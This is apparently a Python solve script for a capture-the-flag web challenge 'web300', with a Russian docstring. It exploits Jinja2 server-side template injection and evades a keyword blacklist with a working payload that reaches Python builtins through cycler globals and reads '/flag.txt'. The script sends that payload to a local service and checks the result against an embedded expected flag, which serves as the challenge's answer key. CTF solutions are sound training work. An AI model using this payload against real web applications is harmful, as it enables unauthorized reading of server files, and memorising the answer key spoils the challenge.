#!/usr/bin/env python3
"""Решение web300: SSTI в обход чёрного списка.
Запуск shell (os.popen и т.п.) заблокирован, поэтому читаем файл встроенной
функцией open(), до которой добираемся через globals одного из объектов Jinja2:
  {{ cycler.__init__.__globals__.__builtins__.open('/flag.txt').read() }}
В payload нет ни одного запрещённого слова, поэтому фильтр его пропускает.
Запуск: python3 solve/solve.py [базовый URL]
"""
import sys
import urllib.parse
import urllib.request

EXPECTED = "urfu{ssti_leads_to_rce}"
PAYLOAD = "{{cycler.__init__.__globals__.__builtins__.open('/flag.txt').read()}}"


def solve(base):
    url = base.rstrip("/") + "/?" + urllib.parse.urlencode({"name": PAYLOAD})
    with urllib.request.urlopen(url, timeout=10) as r:
        body = r.read().decode()
    start = body.find("urfu{")
    return body[start:body.find("}", start) + 1] if start != -1 else body


if __name__ == "__main__":
    base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8103"
    flag = solve(base)
    print(flag)
    sys.exit(0 if flag == EXPECTED else 1)
